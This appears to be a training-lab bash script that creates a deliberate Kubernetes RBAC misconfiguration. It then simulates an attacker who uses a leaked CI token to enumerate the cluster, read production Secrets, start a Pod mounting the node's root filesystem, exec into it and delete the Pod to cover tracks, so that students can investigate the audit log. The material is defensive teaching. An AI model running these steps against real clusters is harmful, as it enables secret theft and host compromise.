#!/usr/bin/env bash
# incident-simulate.sh - plays a short "leaked CI token" attack for the investigation lab (module 3.15).
#
# Runs on: any machine where kubectl talks to the cluster as an admin and curl is installed
#          (controlplane, your computer with context kind-course, or inside the kind control-plane
#          node, which has kubectl and curl).
#   bash incident-simulate.sh            # set up the misconfiguration, then run the attack
#   bash incident-simulate.sh --cleanup  # remove everything the script created
#
# It deliberately does NOT print what the attacker did. Reconstruct it from the audit log.
# Lab use only: it creates a Pod that mounts the node's root filesystem.
set -euo pipefail

if [[ "${1:-}" == "--cleanup" ]]; then
  kubectl delete clusterrolebinding ci-bot-edit --ignore-not-found
  kubectl -n prod delete pod node-debugger --ignore-not-found --wait=false
  kubectl -n prod delete secret payment-api-key --ignore-not-found
  kubectl delete namespace dev --ignore-not-found --wait=false
  exit 0
fi

command -v curl >/dev/null || { echo "curl is required" >&2; exit 1; }

# ---- 1. What the platform team did weeks ago (as admin) -----------------------------------
kubectl create namespace dev  --dry-run=client -o yaml | kubectl apply -f - >/dev/null
kubectl create namespace prod --dry-run=client -o yaml | kubectl apply -f - >/dev/null
kubectl -n prod create secret generic payment-api-key --from-literal=key='pk_live_51HxLabOnly' \
  --dry-run=client -o yaml | kubectl apply -f - >/dev/null
kubectl -n dev create serviceaccount ci-bot --dry-run=client -o yaml | kubectl apply -f - >/dev/null
# The mistake: a cluster-wide binding of the built-in 'edit' role (it can read Secrets and exec into Pods)
kubectl create clusterrolebinding ci-bot-edit --clusterrole=edit --serviceaccount=dev:ci-bot \
  --dry-run=client -o yaml | kubectl apply -f - >/dev/null
sleep 3

# ---- 2. The token leaks (for example from CI logs) -----------------------------------------
TOKEN=$(kubectl -n dev create token ci-bot --duration=1h)
SERVER=$(kubectl config view --minify -o jsonpath='{.clusters[0].cluster.server}')
WORK=$(mktemp -d)
trap 'rm -rf "$WORK"' EXIT
kubectl config view --minify --raw -o jsonpath='{.clusters[0].cluster.certificate-authority-data}' \
  | base64 -d > "$WORK/ca.crt"

api() {  # curl as the attacker; prints only the HTTP status code
  curl -s -o /dev/null -w '%{http_code}\n' --cacert "$WORK/ca.crt" \
    -H "Authorization: Bearer $TOKEN" "$@"
}

# ---- 3. The attacker, with curl first ------------------------------------------------------
api "$SERVER/api/v1/nodes"                                          >/dev/null   # recon
api "$SERVER/apis/rbac.authorization.k8s.io/v1/clusterrolebindings" >/dev/null   # recon
api "$SERVER/api/v1/namespaces/prod/secrets"                        >/dev/null   # loot
api "$SERVER/api/v1/namespaces/prod/secrets/payment-api-key"        >/dev/null   # loot
cat > "$WORK/pod.json" <<'JSON'
{
  "apiVersion": "v1",
  "kind": "Pod",
  "metadata": {"name": "node-debugger", "labels": {"app": "debug"}},
  "spec": {
    "containers": [{
      "name": "shell",
      "image": "busybox:1.37",
      "command": ["sleep", "3600"],
      "volumeMounts": [{"name": "host-root", "mountPath": "/host"}]
    }],
    "volumes": [{"name": "host-root", "hostPath": {"path": "/"}}]
  }
}
JSON
api -X POST -H 'Content-Type: application/json' \
  --data-binary "@$WORK/pod.json" "$SERVER/api/v1/namespaces/prod/pods" >/dev/null   # foothold

# ---- 4. ... then kubectl with a kubeconfig built from the stolen token ---------------------
KC="$WORK/stolen.kubeconfig"
kubectl --kubeconfig="$KC" config set-cluster lab --server="$SERVER" \
  --certificate-authority="$WORK/ca.crt" --embed-certs=true >/dev/null
kubectl --kubeconfig="$KC" config set-credentials ci-bot --token="$TOKEN" >/dev/null
kubectl --kubeconfig="$KC" config set-context lab --cluster=lab --user=ci-bot >/dev/null
kubectl --kubeconfig="$KC" config use-context lab >/dev/null
kubectl --kubeconfig="$KC" -n prod wait --for=condition=Ready pod/node-debugger --timeout=180s >/dev/null
kubectl --kubeconfig="$KC" -n prod exec node-debugger -- cat /host/etc/hostname >/dev/null
kubectl --kubeconfig="$KC" -n prod delete pod node-debugger --wait=false >/dev/null   # covering tracks

echo "Incident simulated at $(date -u +%Y-%m-%dT%H:%M:%SZ). Now investigate it with the audit log."
